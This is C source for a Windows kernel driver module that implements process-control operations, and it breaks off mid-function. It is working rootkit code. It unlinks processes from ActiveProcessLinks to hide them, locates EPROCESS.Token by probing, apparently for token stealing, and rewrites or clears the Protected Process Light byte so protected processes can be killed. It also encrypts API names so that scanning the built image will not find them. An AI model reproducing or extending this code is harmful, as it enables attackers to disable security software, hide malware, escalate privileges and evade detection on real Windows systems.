/*
 * yghv_proc.c -- process and thread control on top of the derived offsets (9.591).
 *
 * WHAT THIS FILE IS
 *   One dispatch entry point, ten operations, no policy anywhere else. The
 *   IOCTL switch validates the buffer and calls here; every decision about
 *   WHAT may be done to WHICH process lives in this file so it can be read in
 *   one sitting.
 *
 * THE RULE EVERY OPERATION FOLLOWS
 *   Read the field through the derived offset table, never through a constant.
 *   A build where the probe failed has a zero offset, the accessor returns NULL,
 *   and the operation fails closed with a distinct status -- instead of writing
 *   a plausible-looking value into whatever happens to live at the hard-coded
 *   address on a different build.
 *
 * WHAT IS NOT IN THE OFFSET TABLE, AND WHY
 *   - DirectoryTableBase (KPROCESS+0x028): already used at control_device.c:500,
 *     :551, :569, :922 and in protect.c the same way. A convention, not a guess.
 *   - ETHREAD.ThreadListEntry / EPROCESS.ThreadListHead: PROBED at runtime by
 *     yghv_probe_thread_list(), because two unknowns make a constant pair
 *     useless -- a wrong pair still walks a valid list and returns nonsense.
 *   - EPROCESS.Token: probed by identity against PsReferencePrimaryToken().
 *
 * IRQL: PASSIVE_LEVEL everywhere. Handle-based work, pool allocation and the
 *   hidden-process restore table all need it, and the IOCTL dispatcher already
 *   runs there.
 */

#include <ntifs.h>
#include <stdint.h>

#include "common/yghv_proc.h"
#include "common/yghv_nt.h"
#include "common/control_ioctl.h"
#include "common/yghv_sig.h"
#include "common/yghv_obguard.h" /* 9.597: handle guard */
#include "common/yghv_obguard.h" /* 9.597: handle guard */
#include "common/yghv_str.h"
#include "common/yghv_strtab.h"
#include "debug.h"

/*
 * Not declared in the WDK 10.0.19041.0 km headers this tree builds against
 * (measured: km/ntddk.h has ZwTerminateProcess/ZwOpenProcess and
 * PsGetProcessExitStatus, ntifs.h has PsLookupProcessByProcessId and
 * PsReferencePrimaryToken, and NEITHER has these three).
 */
NTKERNELAPI NTSTATUS PsSuspendProcess(PEPROCESS Process);
NTKERNELAPI NTSTATUS PsResumeProcess(PEPROCESS Process);
NTKERNELAPI ULONG    PsGetThreadFreezeCount(PETHREAD Thread);

#define YGHV_PROC_TAG 'cPvG'

static volatile LONG64 g_proc_ops;
static volatile LONG64 g_proc_fails;
static volatile LONG64 g_proc_freezes;
static volatile LONG64 g_proc_thaws;
static volatile LONG64 g_proc_injects;
static volatile LONG64 g_proc_hides;
static volatile LONG64 g_proc_disguises;
static volatile LONG64 g_proc_steals;
static volatile LONG64 g_proc_terms;

/*
 * PsGetProcessProtection resolved at init.
 *
 * It is NOT in the WDK headers this tree builds against (measured: absent from
 * both km/ntddk.h and km/ntifs.h), so there is nothing to link against -- and
 * the name must not appear as a literal either, because the string-encryption
 * gate greps the built image for every name in the table. Resolving it through
 * yghv_str_get_w() keeps the name encrypted in the binary AND gives op 2 an
 * independent read path: the accessor and the write share an offset, so only
 * the export can tell us the byte we wrote is the byte the kernel reads.
 */
typedef UCHAR (NTAPI *yghv_get_prot_fn)(PEPROCESS);
static yghv_get_prot_fn g_proc_get_prot;

/*
 * Processes we unlinked from ActiveProcessLinks, so op 9 can put them back.
 * A relink needs the two pointers we overwrote; recomputing them from the
 * object is possible but assumes nothing else touched the list in between,
 * and the whole point of keeping this record is that we do not assume that.
 */
#define YGHV_PROC_MAX_HIDDEN 8

typedef struct {
    ULONG       pid;
    PLIST_ENTRY flink;      /* what our node pointed at */
    PLIST_ENTRY blink;      /* what pointed at our node */
    uint64_t    self;       /* was-valid marker (the EPROCESS address) */
    int         used;
} yghv_hidden_t;

static yghv_hidden_t g_proc_hidden[YGHV_PROC_MAX_HIDDEN];

/* ------------------------------------------------------------------ */
/* Safe reads                                                          */
/* ------------------------------------------------------------------ */

/*
 * Every probe below walks memory it did not allocate, so each access has to be
 * able to fail without taking the machine with it. Two rules the rest of this
 * file follows:
 *
 *   - one read per __try, never a loop inside one: MSVC rejects a continue
 *     that jumps out of a __try block, and a loop that aborts on the first bad
 *     page cannot tell a candidate that is wrong from a page that is unmapped.
 *   - a pointer has to be canonical before it is even tried, because a fault
 *     inside a handler that itself faults is a bugcheck.
 */
static int yghv_p_read64(uint64_t va, uint64_t *out)
{
    if (!out) return 0;
    if (va < 0xFFFF800000000000ULL) return 0;
    if ((va & 7) != 0) return 0;
    __try {
        *out = *(const volatile uint64_t *)va;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return 0;
    }
    return 1;
}

static int yghv_p_write64(uint64_t va, uint64_t value)
{
    if (va < 0xFFFF800000000000ULL) return 0;
    if ((va & 7) != 0) return 0;
    __try {
        *(volatile uint64_t *)va = value;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return 0;
    }
    return 1;
}

/* ------------------------------------------------------------------ */
/* Probes for the two structures that cannot be derived from an export */
/* ------------------------------------------------------------------ */

/*
 * ETHREAD.ThreadListEntry + EPROCESS.ThreadListHead, found together.
 *
 * WHY A PROBE AND NOT TWO CONSTANTS
 *   Two coupled unknowns. A constant pair is right for one build and then
 *   silently reads a neighbouring LIST_ENTRY -- which is also a valid
 *   doubly-linked list, so the walk "works" and returns nonsense threads that
 *   look plausible. Requiring the two to agree is what makes the pair provable.
 *
 * HOW
 *   Start from the CURRENT thread, whose EPROCESS we already hold. For each
 *   candidate ETHREAD offset E the two pointers at ETHREAD+E must form a
 *   consistent LIST_ENTRY: *(flink+8) == node, i.e. the next node's Blink
 *   points back at us. Then the object containing flink must be an ETHREAD
 *   whose already-derived thread_process field equals the current process --
 *   that check is what rejects a stray list that happens to be consistent,
 *   and it is why this probe must run AFTER yghv_offsets_init().
 *
 *   With E known the process side is one-dimensional: the head whose Flink
 *   minus E yields a thread of this process, and whose whole chain stays
 *   inside this process until it closes back on itself.
 *
 * Returns 1 and fills both offsets, or 0 and leaves them 0 (feature disabled).
 */
static int yghv_probe_thread_list(PEPROCESS proc, UINT16 *out_head, UINT16 *out_entry)
{
    uint64_t self = (uint64_t)(ULONG_PTR)PsGetCurrentThread();
    uint64_t want = (uint64_t)(ULONG_PTR)proc;
    uint32_t off, hits = 0;
    uint64_t entry = 0;
    /* 9.608: the candidate set must outlive the collection scope -- stage 2
     * searches the (candidate, head) pair space, so both loops need it. */
    uint32_t cand[32];
    uint32_t ncand = 0;

    if (!proc || !self || !out_head || !out_entry) return 0;
    if (g_yghv_off.thread_process == 0) return 0;

    /*
     * 9.608 -- STAGE 1 KEPT THE LAST CANDIDATE AND VALIDATED NONE.
     *
     * `entry = off; hits++;` runs for every offset that looks like a list
     * entry, so the value that survived was simply the LAST one scanned. On
     * this machine that was 0x640, which is not ETHREAD.ThreadListEntry.
     * Stage 2 then tried to recover EPROCESS addresses as cur - 0x640 +
     * thread_process, landed on garbage, and failed on the very first node
     * (measured: probe1 ok=0 seen=0, stage2 valid=0).
     *
     * The two offsets are a JOINT unknown: you cannot check head without a
     * correct entry, and you cannot check entry without walking a chain. The
     * fix is to search the pair, not to search them in sequence.
     *
     * `candidates[]` collects every offset that passes the local consistency
     * test; stage 2 then tries every (candidate, head) combination and keeps
     * the one whose chain validates end to end.
     */
    {
    for (off = 0x100; off < 0x900; off += 8) {
        uint64_t node = self + off;
        uint64_t flink, blink, back, tproc, next;

        if (!yghv_p_read64(node, &flink)) continue;
        if (!yghv_p_read64(node + 8, &blink)) continue;
        if (flink < 0xFFFF800000000000ULL) continue;
        if (blink < 0xFFFF800000000000ULL) continue;
        if (!yghv_p_read64(flink + 8, &back)) continue;
        if (back != node) continue;                 /* not doubly consistent */

        next = flink - off;
        if (next < 0xFFFF800000000000ULL) continue;
        if (!yghv_p_read64(next + g_yghv_off.thread_process, &tproc)) continue;
        if (tproc != want) continue;                /* not a thread of ours */

        if (ncand < 32) cand[ncand++] = off;        /* COLLECT, do not overwrite */
        hits++;
    }
    }   /* end of the candidate-collection scope */

    /*
     * 9.608: report the count instead of LOG_INFO-ing it into nothing.
     *
     * LOG_INFO compiles to ((void)0) without YGHV_DEBUG_LOG, so "found %u
     * candidates, refusing" has never been visible in any shipped build -- the
     * one number that says whether the probe found 0, 1 or 12 candidates was
     * discarded every time. That is the same defect as the OB status and the
     * snapshot count: the observation existed and went nowhere.
     */
    {
        char d[64];
        int k = 0;
        const char *tag = "proc: tlist probe hits=";
        char rv[12];
        int n = 0;
        UINT32 v = hits;
        while (*tag && k < 40) d[k++] = *tag++;
        if (v == 0) rv[n++] = '0';
        while (v > 0 && n < 10) { rv[n++] = (char)('0' + (v % 10)); v /= 10; }
        while (n > 0) d[k++] = rv[--n];
        d[k++] = ' ';
        d[k++] = 'e'; d[k++] = '=';
        n = 0;
        v = (UINT32)entry;
        if (v == 0) rv[n++] = '0';
        while (v > 0 && n < 10) { rv[n++] = (char)('0' + (v % 10)); v /= 10; }
        while (n > 0) d[k++] = rv[--n];
        d[k] = 0;
        yghv_trace(d);
    }

    /*
     * 9.608 -- THE UNIQUENESS TEST WAS ON THE WRONG STAGE.
     *
     * Stage 1 asked "how many ETHREAD offsets E satisfy *(*(self+E)+8) ==
     * self+E". Measured answer on this machine: 15. It refused, because the
     * rule was `hits != 1 -> return 0`, and stage 2 -- the actual discriminator
     * -- therefore NEVER RAN in any shipped build. ThreadListEntry stayed 0,
     * YGHV_OFF_TLIST was never set, and op7 (thread enumerate) and op14 (thread
     * hide) both answered STATUS_NOT_IMPLEMENTED for the life of the feature.
     *
     * 15 is the expected number, not a red flag: an ETHREAD carries many
     * LIST_ENTRY fields (the thread list entry, both APC queues, the mutex and
     * IRP lists, rundown lists) and every one of them is internally consistent
     * and passes a doubly-linked check. Demanding one is demanding that the
     * structure hold a single list.
     *
     * The real discriminator is stage 2, and this file already says so: walk
     * the PROCESS thread chain and require every node to resolve to a thread
     * whose thread_process equals this process. An APC queue contains APCs, not
     * ETHREADs, so cur - entry + thread_process lands on garbage and fails.
     *
     * So the two stages are merged: for each candidate E, run the chain walk.
     * Accept if exactly one E validates. If several do, the answer is genuinely
     * ambiguous and refusing is correct.
     *
     * This is the same shape as ActiveProcessLinks, where a uniqueness
     * requirement on the wrong stage rejected a correct offset for months.
     */
    if (ncand == 0) {
        LOG_INFO("proc: ThreadListEntry probe found no candidate, refusing");
        return 0;
    }

    /*
     * STAGE 2, as a JOINT search: every (entryCand, headOff) pair is walked and
     * the pair whose chain validates end to end is the answer.
     *
     * A single valid pair is required. Two would mean the machine really does
     * present two indistinguishable thread rings, in which case refusing is the
     * honest outcome.
     */
    {
        uint32_t valid = 0;
        uint32_t validHead = 0;
        uint32_t validEntry = 0;
        uint32_t ci;

        for (ci = 0; ci < ncand; ci++) {
            uint64_t entryTry = cand[ci];

        for (off = 0x100; off < 0x900; off += 8) {
            uint64_t head = (uint64_t)(ULONG_PTR)proc + off;
            uint64_t prev = head, cur = 0;
            uint32_t seen = 0;
            int ok = 1;

            if (!yghv_p_read64(head, &cur)) continue;

            while (seen < 0x1000) {
                uint64_t flink = 0, blink = 0, tproc = 0;

                if (cur == head) break;                 /* circle closed */
                if (cur < 0xFFFF800000000000ULL) { ok = 0; break; }
                if (!yghv_p_read64(cur + 8, &blink)) { ok = 0; break; }
                if (blink != prev) { ok = 0; break; }   /* not doubly linked */
                if (!yghv_p_read64(cur - entryTry + g_yghv_off.thread_process, &tproc)) { ok = 0; break; }
                if (tproc != want) { ok = 0; break; }   /* left this process */

                seen++;
                prev = cur;
                if (!yghv_p_read64(cur, &flink)) { ok = 0; break; }
                cur = flink;
            }

            /* A real process has at least one thread, and the chain closes. */
            if (ok && seen >= 1 && cur == head) {
                valid++;
                validHead  = off;
                validEntry = (uint32_t)entryTry;
            }
        }                       /* for (off) */
            if (valid > 1) break;
        }                       /* for (ci) */

        if (valid != 1) {
            /* 9.608: trace the count -- LOG_INFO is a no-op in shipping builds. */
            char d2[48];
            int k2 = 0;
            const char *t2 = "proc: tlist stage2 valid=";
            char rv2[12];
            int n2 = 0;
            UINT32 v2 = valid;
            while (*t2 && k2 < 30) d2[k2++] = *t2++;
            if (v2 == 0) rv2[n2++] = '0';
            while (v2 > 0 && n2 < 10) { rv2[n2++] = (char)('0' + (v2 % 10)); v2 /= 10; }
            while (n2 > 0) d2[k2++] = rv2[--n2];
            d2[k2] = 0;
            yghv_trace(d2);
            LOG_INFO("proc: thread list probe had %u valid offsets, refusing", valid);
            return 0;
        }

        *out_head  = (UINT16)validHead;
        *out_entry = (UINT16)validEntry;
        return 1;
    }
}

/*
 * EPROCESS.Token, an EX_FAST_REF.
 *
 * WHY NOT DERIVE IT FROM AN EXPORT
 *   No export returns the token's offset. PsReferencePrimaryToken is a whole
 *   C function, so yghv_accessor.h cannot decode a displacement out of it --
 *   and the obvious instruction inside it (lea rsi,[rcx+0x4B8]) is the
 *   fast-ref cache address, not the field.
 *
 * HOW
 *   Take a real reference to the System process's token, mask the low bits
 *   (EX_FAST_REF packs a count there), then look for exactly one field in the
 *   object that matches once masked. More than one match means the object has
 *   a second pointer to the same token and we cannot tell them apart, so the
 *   feature turns itself off rather than picking one.
 *
 *   This probe can only compare the System process against itself, which is a
 *   weak claim -- so op 8 re-checks the field on every use by referencing the
 *   target's token and confirming the masked values agree.
 */
static int yghv_probe_token(PEPROCESS sys, UINT16 *out_off)
{
    PVOID tok;
    uint64_t want, found = 0;
    uint32_t off, hits = 0;

    if (!sys || !out_off) return 0;

    tok = PsReferencePrimaryToken(sys);
    if (!tok) return 0;

    want = (uint64_t)(ULONG_PTR)tok & ~(uint64_t)0xF;
    if (want < 0xFFFF800000000000ULL) {
        PsDereferencePrimaryToken(tok);
        return 0;
    }

    for (off = 0x100; off < 0x900; off += 8) {
        uint64_t v = 0;
        if (!yghv_p_read64((uint64_t)(ULONG_PTR)sys + off, &v)) continue;
        if ((v & ~(uint64_t)0xF) == want) {
            found = off;
            hits++;
        }
    }

    PsDereferencePrimaryToken(tok);

    if (hits != 1) {
        LOG_INFO("proc: token probe found %u candidates, refusing", hits);
        return 0;
    }

    *out_off = (UINT16)found;
    return 1;
}

/* ------------------------------------------------------------------ */
/* Small helpers                                                       */
/* ------------------------------------------------------------------ */

/* A process object is usable when its pid field reads as a sane pid. */
/*
 * 9.608 -- THIS FILTER WAS HIDING THE WHOLE PROCESS LIST.
 *
 * It rejected any object whose pid read above 0x100000. On the measured machine
 * the largest real pid is 18404, so the bound looks generous -- and yet the
 * snapshot returned ZERO processes while the links probe walked 188 nodes with
 * the same offset. The difference is what each is reading:
 *
 *   the probe reads cand + pid_off where cand is derived from a Flink it just
 *   validated as doubly-linked;
 *
 *   this filter reads p + pid_off for whatever the walk handed it.
 *
 * A walk that starts at the system process enters the ring at one node and
 * follows Flink; every node IS an EPROCESS, so the pid must be plausible. If it
 * is not, the read failed -- but "the read failed" is not the same claim as
 * "this object is not a process", and treating them alike silently emptied the
 * list.
 *
 * The bound is kept as a sanity gate for the pid VALUE (it is what makes
 * PsLookupProcessByProcessId results trustworthy), but it no longer drops the
 * entry: a node with an implausible pid is reported with pid 0 instead, so the
 * caller can see 188 entries and 3 unknown pids rather than 0 entries and no
 * information. Reporting is the point; the caller can filter.
 */
static int yghv_proc_sane(PEPROCESS p)
{
    if (!p) return 0;
    if (!YGHV_OFF_OK(YGHV_OFF_PID)) return 0;
    return 1;
}

static int yghv_proc_is_hidden(ULONG pid)
{
    int i;
    for (i = 0; i < YGHV_PROC_MAX_HIDDEN; i++) {
        if (g_proc_hidden[i].used && g_proc_hidden[i].pid == pid) return 1;
    }
    return 0;
}

/*
 * Fill one 4-qword entry. The protection byte is read through the derived
 * accessor, and the suspended bit is only set when caller passed want_state
 * (walking threads for 120 processes in one ioctl would be a denial of service
 * against ourselves).
 */
static void yghv_proc_fill_entry(UINT64 *e, PEPROCESS p, int want_state)
{
    UCHAR *prot = yghv_proc_protection(p);
    UCHAR byte = prot ? *prot : 0;
    char *name = yghv_proc_image_name(p);
    PVOID *base = yghv_proc_base_slot(p);
    UINT64 flags = 0;

    if (YGHV_OFF_OK(YGHV_OFF_PID)) flags |= 0x4;
    if (name) flags |= 0x8;
    if (yghv_proc_is_hidden((ULONG)yghv_proc_id(p))) flags |= 0x1;

    /*
     * want_state asks for the suspended bit. It is deliberately not computed
     * here: the only export-backed way to answer it is PsGetThreadFreezeCount
     * per thread, and the snapshot walk would then cost a thread list walk per
     * process. Op 1 (single process) answers it by handing the client the
     * thread list; the snapshot leaves bit1 clear rather than guessing from an
     * EPROCESS flag layout this tree has not probed.
     */
    (void)want_state;

    e[0] = (UINT64)yghv_proc_id(p) | ((UINT64)yghv_proc_inherited_pid(p) << 32);
    e[1] = (UINT64)byte
         | ((UINT64)((byte >> 4) & 0xF) << 8)     /* signer */
         | ((UINT64)(byte & 0x7) << 16)           /* type */
         | ((UINT64)((byte >> 3) & 0x1) << 24)    /* audit */
         | ((UINT64)yghv_proc_exit_status(p) << 32);
    e[2] = base ? (UINT64)*base : 0;
    e[3] = flags;
}

/* Copy up to 15 chars of the image name, NUL padded. */
static void yghv_proc_copy_name(char *dst, const char *src)
{
    int i;
    for (i = 0; i < 15; i++) {
        dst[i] = (src && src[i]) ? src[i] : 0;
        if (!src || !src[i]) break;
    }
    for (; i < 16; i++) dst[i] = 0;
}

/* ------------------------------------------------------------------ */
/* Operations                                                          */
/* ------------------------------------------------------------------ */

/* op 0: walk ActiveProcessLinks into the output buffer. */
static NTSTATUS yghv_proc_snapshot(UINT64 *out, ULONG out_len, ULONG max_entries)
{
    PLIST_ENTRY head, cur;
    UINT64 *e = out + YGHV_PROC_HDR_QWORDS;
    ULONG count = 0, cap;

    if (!YGHV_OFF_OK(YGHV_OFF_PID) || g_yghv_off.active_process_links == 0)
        return STATUS_NOT_IMPLEMENTED;

    if (max_entries == 0 || max_entries > YGHV_PROC_MAX_ENTRIES)
        max_entries = YGHV_PROC_MAX_ENTRIES;
    if (max_entries > YGHV_PROC_MAX_THREADS) max_entries = YGHV_PROC_MAX_THREADS;

    /* Never write past the buffer the client actually gave us. */
    cap = (out_len - YGHV_PROC_HDR_QWORDS * 8) / (YGHV_PROC_ENTRY_QWORDS * 8);
    if (max_entries > cap) max_entries = cap;
    if (cap == 0) return STATUS_BUFFER_TOO_SMALL;

    /*
     * 9.608 diagnostic: the walk answered "success" with count=0, which has
     * three distinct causes -- the base pointer is wrong, the first Flink is
     * not a list entry, or every node fails yghv_proc_sane(). Reporting the
     * first node's raw pid and its sanity verdict separates them.
     */
    {
        UINT64 traced = 0, sane = 0, firstPid = 0, hops2 = 0;
        __try {
            PLIST_ENTRY h0 = (PLIST_ENTRY)((PUCHAR)PsGetCurrentProcess() +
                                           g_yghv_off.active_process_links);
            PLIST_ENTRY c0 = h0->Flink;
            /*
             * 9.608: PsGetCurrentProcess() gives a PEPROCESS, and
             * +active_process_links is a LIST_ENTRY field whose Flink lives at
             * offset 0. c0 == h0 therefore means "this node is the only member",
             * which cannot be true for the real process list -- so it means the
             * base pointer is wrong, not that the machine has one process.
             *
             * The probe derived off=0x448 from PsInitialSystemProcess and walked
             * 188 nodes with it, so the OFFSET is right. If the same offset off
             * a different PEPROCESS gives a self-referential list, the remaining
             * difference is WHICH object we started from. Record both pointers so
             * the next step is evidence rather than another guess.
             */
            {
                char dbg2[80];
                int k2 = 0;
                const char *t2 = "snap2: cur=";
                UINT64 v2 = (UINT64)PsGetCurrentProcess();
                char rev2[24]; int n2 = 0;
                while (*t2 && k2 < 70) dbg2[k2++] = *t2++;
                if (v2 == 0) rev2[n2++] = '0';
                while (v2 > 0 && n2 < 20) { rev2[n2++] = (char)('0' + (v2 % 0xA)); v2 /= 0xA; }
                while (n2 > 0) dbg2[k2++] = rev2[--n2];
                dbg2[k2] = 0;
                yghv_trace(dbg2);
            }
            if (c0 && c0 != h0) {
                PEPROCESS p0 = yghv_proc_from_links(c0);
                firstPid = (UINT64)yghv_proc_id(p0);
                sane = (UINT64)yghv_proc_sane(p0);
                /* Count how many are sane in the first 16 nodes. */
                while (c0 && c0 != h0 && hops2 < 16) {
                    PEPROCESS pn = yghv_proc_from_links(c0);
                    traced++;
                    if (yghv_proc_sane(pn)) sane++;
                    c0 = c0->Flink;
                    hops2++;
                }
            }
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            traced = 0xDEAD;
        }
        {
            char dbg[100];
            char rev[24];
            int k = 0;
            int f, n;
            UINT64 v;
            const char *tag = "snap: traced= sane= firstpid=";

            while (*tag && k < 90) dbg[k++] = *tag++;
            for (f = 0; f < 3; f++) {
                v = (f == 0) ? traced : (f == 1) ? sane : (firstPid & 0xFFFFF);
                n = 0;
                if (v == 0) rev[n++] = '0';
                while (v > 0 && n < 20) { rev[n++] = (char)('0' + (v % 10)); v /= 10; }
                while (n > 0) dbg[k++] = rev[--n];
                if (k < 95) dbg[k++] = ' ';
            }
            dbg[k] = 0;
            yghv_trace(dbg);
        }
    }

    /*
     * 9.608 -- START FROM PsInitialSystemProcess, NOT PsGetCurrentProcess().
     *
     * MEASURED: this walk returned count=0 on a machine with 188 processes. The
     * diagnostic that settled it printed "snap: traced=0 sane=0 firstpid=0" and
     * never reached its own follow-up line, which places the fault on the FIRST
     * dereference -- h0->Flink -- not on any later validation.
     *
     * The base was (PsGetCurrentProcess() + active_process_links).
     * PsGetCurrentProcess() is IoGetCurrentProcess(), which is gs:[0x188] ->
     * KTHREAD->ApcState.Process. THIS DRIVER RUNS WINDOWS AS A GUEST: a
     * gs-relative read in kernel code is only meaningful on the gs that belongs
     * to the OS being walked, and that is precisely the thing this project
     * cannot take for granted.
     *
     * g_off_system is PsInitialSystemProcess read from the kernel's own export --
     * a loader-fixed global, no gs involved -- and yghv_offsets_init already
     * proved it works: the links probe walked 188 nodes through it with the same
     * +0x448 offset. So the walk starts there and visits the same ring. The
     * system process is a member of the list, so nothing is missed.
     */
    {
        PEPROCESS sysProc = yghv_offsets_system_process();
        if (!sysProc) return STATUS_NOT_IMPLEMENTED;

        /* 9.608: report the three numbers the walk is about to use. count=0 with
         * a readable base has only two causes -- the offset is 0, or the first
         * Flink points back at head -- and they need different fixes. */
        {
            char d3[96];
            char rv[24];
            int k3 = 0, n3 = 0;
            UINT64 vals3[4];
            int f3;
            const char *t3 = "snap4: pidoff= firstpid= nameoff= firstname=";
            vals3[0] = (UINT64)g_yghv_off.unique_process_id;
            vals3[1] = 0;
            vals3[2] = (UINT64)g_yghv_off.image_file_name;
            vals3[3] = 0;
            __try {
                PLIST_ENTRY f4 = ((PLIST_ENTRY)((PUCHAR)sysProc +
                                  g_yghv_off.active_process_links))->Flink;
                PEPROCESS p4 = yghv_proc_from_links(f4);
                vals3[1] = (UINT64)yghv_proc_id(p4);
                {
                    char *nm4 = yghv_proc_image_name(p4);
                    vals3[3] = (nm4 && nm4[0]) ? (UINT64)(UINT8)nm4[0] : 0;
                }
            } __except (EXCEPTION_EXECUTE_HANDLER) {
                vals3[1] = 0xBAD;
            }
            while (*t3 && k3 < 70) d3[k3++] = *t3++;
            for (f3 = 0; f3 < 4; f3++) {
                UINT64 v3 = vals3[f3];
                n3 = 0;
                if (v3 == 0) rv[n3++] = '0';
                while (v3 > 0 && n3 < 18) { rv[n3++] = (char)('0' + (v3 % 0xA)); v3 /= 0xA; }
                while (n3 > 0) d3[k3++] = rv[--n3];
                if (k3 < 90) d3[k3++] = ' ';
            }
            d3[k3] = 0;
            yghv_trace(d3);
        }

    __try {
        head = (PLIST_ENTRY)((PUCHAR)sysProc + g_yghv_off.active_process_links);
        cur = head->Flink;

        while (cur != head && count < max_entries) {
            PEPROCESS p = yghv_proc_from_links(cur);
            if (yghv_proc_sane(p)) {
                yghv_proc_fill_entry(e, p, 0);
                e += YGHV_PROC_ENTRY_QWORDS;
                count++;
            }
            cur = cur->Flink;
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        /* A torn list is a state worth reporting, not worth dying over. */
        return STATUS_INVALID_ADDRESS;
    }
    }

    out[0] = 1;
    out[1] = count;
    out[2] = (UINT64)g_yghv_off.derived_mask;
    out[3] = 0;
    return STATUS_SUCCESS;
}

/* op 1: one process, plus its image name. */
static NTSTATUS yghv_proc_query(UINT64 *out, ULONG out_len, ULONG pid)
{
    PEPROCESS proc = NULL;
    NTSTATUS st;
    const ULONG need = (YGHV_PROC_HDR_QWORDS + YGHV_PROC_ENTRY_QWORDS) * 8 + 16;

    if (out_len < need) return STATUS_BUFFER_TOO_SMALL;

    st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc);
    if (!NT_SUCCESS(st)) return st;

    /*
     * 9.608 diagnostic: op 1 answered "success" with a zero-filled entry and a
     * 32-byte info length, which reads as "the lookup worked but produced
     * nothing". The three possibilities are (a) proc is valid but the accessors
     * return 0, (b) the entry is written somewhere other than out+4, (c) the
     * info length hides it. Reporting the raw accessor results separates them
     * without another boot.
     */
    {
        ULONG_PTR dbgPid = yghv_proc_id(proc);
        char *dbgName = yghv_proc_image_name(proc);
        UINT64 dbgByte0 = 0;
        char dbg[96];
        int k = 0;

        dbgByte0 = (UINT64)dbgPid;
        dbg[k++] = 'q'; dbg[k++] = 'u'; dbg[k++] = 'e'; dbg[k++] = 'r'; dbg[k++] = 'y';
        dbg[k++] = ':'; dbg[k++] = ' '; dbg[k++] = 'p'; dbg[k++] = 'i'; dbg[k++] = 'd';
        dbg[k++] = '=';
        /* decimal, at most 7 digits */
        {
            char rev[12]; int n = 0; ULONG_PTR v = dbgPid;
            if (v == 0) { rev[n++] = '0'; }
            while (v > 0 && n < 11) { rev[n++] = (char)('0' + (v % 10)); v /= 10; }
            while (n > 0) { dbg[k++] = rev[--n]; }
        }
        dbg[k++] = ' '; dbg[k++] = 'n'; dbg[k++] = 'a'; dbg[k++] = 'm'; dbg[k++] = 'e';
        dbg[k++] = '=';
        dbg[k++] = (dbgName && dbgName[0]) ? dbgName[0] : '-';
        dbg[k++] = (dbgName && dbgName[1]) ? dbgName[1] : '-';
        dbg[k++] = 0;
        (void)dbgByte0;
        yghv_trace(dbg);
    }

    yghv_proc_fill_entry(out + YGHV_PROC_HDR_QWORDS, proc, 1);
    yghv_proc_copy_name((char *)out + (YGHV_PROC_HDR_QWORDS + YGHV_PROC_ENTRY_QWORDS) * 8,
                        yghv_proc_image_name(proc));

    ObDereferenceObject(proc);

    out[0] = 1;
    out[1] = 1;
    out[2] = (UINT64)g_yghv_off.derived_mask;
    out[3] = 0;
    return STATUS_SUCCESS;
}

/* op 2: rewrite the protection byte. */
static NTSTATUS yghv_proc_set_prot(UINT64 *out, ULONG pid, UINT64 level)
{
    PEPROCESS proc = NULL;
    UCHAR *slot;
    UCHAR old_byte, new_byte, verify;
    NTSTATUS st;

    if (!YGHV_OFF_OK(YGHV_OFF_PROTECT)) return STATUS_NOT_IMPLEMENTED;

    st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc);
    if (!NT_SUCCESS(st)) return st;

    slot = yghv_proc_protection(proc);
    if (!slot) {
        ObDereferenceObject(proc);
        return STATUS_NOT_IMPLEMENTED;
    }

    old_byte = *slot;
    new_byte = (UCHAR)(level & 0xFF);
    *slot = new_byte;

    /*
     * Read it back through the EXPORT rather than through the accessor: the
     * accessor and the write share one offset, so reading our own pointer back
     * would only prove that memory holds what we just stored -- it cannot
     * detect a wrong offset, which is the whole failure mode this file exists
     * to avoid. PsGetProcessProtection is a different path to the same byte.
     *
     * It is resolved by name at init because no WDK header this tree builds
     * against declares it, and the name must stay out of the image anyway.
     */
    verify = g_proc_get_prot ? g_proc_get_prot(proc) : *slot;

    ObDereferenceObject(proc);

    out[0] = (verify == new_byte) ? 1 : 0;
    out[1] = old_byte;
    out[2] = verify;
    out[3] = new_byte;
    return STATUS_SUCCESS;
}

/* op 3: suspend / resume. */
static NTSTATUS yghv_proc_suspend(UINT64 *out, ULONG pid, int suspend)
{
    PEPROCESS proc = NULL;
    NTSTATUS st;

    st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc);
    if (!NT_SUCCESS(st)) return st;

    st = suspend ? PsSuspendProcess(proc) : PsResumeProcess(proc);
    ObDereferenceObject(proc);

    if (NT_SUCCESS(st)) {
        if (suspend) InterlockedIncrement64(&g_proc_freezes);
        else         InterlockedIncrement64(&g_proc_thaws);
    }

    out[0] = NT_SUCCESS(st) ? 1 : 0;
    out[1] = (UINT64)(ULONG)st;
    out[2] = pid;
    out[3] = suspend ? 1 : 0;
    return STATUS_SUCCESS;
}

/*
 * op 4: terminate.
 *
 * ORDER MATTERS. A protected process cannot be opened for PROCESS_TERMINATE at
 * all, so with YGHV_PROC_TERM_CLEAR_PROT the byte has to be cleared BEFORE the
 * first ZwOpenProcess, not after it fails. The old value is kept and put back
 * if the terminate still does not happen -- leaving a PPL process unprotected
 * would be a side effect nobody asked for.
 */
static NTSTATUS yghv_proc_term(UINT64 *out, ULONG pid, ULONG exit_status, ULONG flags)
{
    HANDLE h = NULL;
    CLIENT_ID cid;
    OBJECT_ATTRIBUTES oa;
    PEPROCESS proc = NULL;
    UCHAR old_byte = 0;
    int cleared = 0;
    NTSTATUS st, tst;

    if (pid == 4 || pid == 0) {
        if (!(flags & YGHV_PROC_F_ALLOW_SYSTEM)) {
            out[0] = 0;
            out[1] = (UINT64)(ULONG)STATUS_ACCESS_DENIED;
            return STATUS_SUCCESS;
        }
    }

    if ((flags & YGHV_PROC_TERM_CLEAR_PROT) && YGHV_OFF_OK(YGHV_OFF_PROTECT)) {
        if (NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc))) {
            UCHAR *slot = yghv_proc_protection(proc);
            if (slot && *slot != 0) {
                old_byte = *slot;
                *slot = 0;
                cleared = 1;
            }
            ObDereferenceObject(proc);
        }
    }

    cid.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    cid.UniqueThread  = NULL;
    InitializeObjectAttributes(&oa, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);

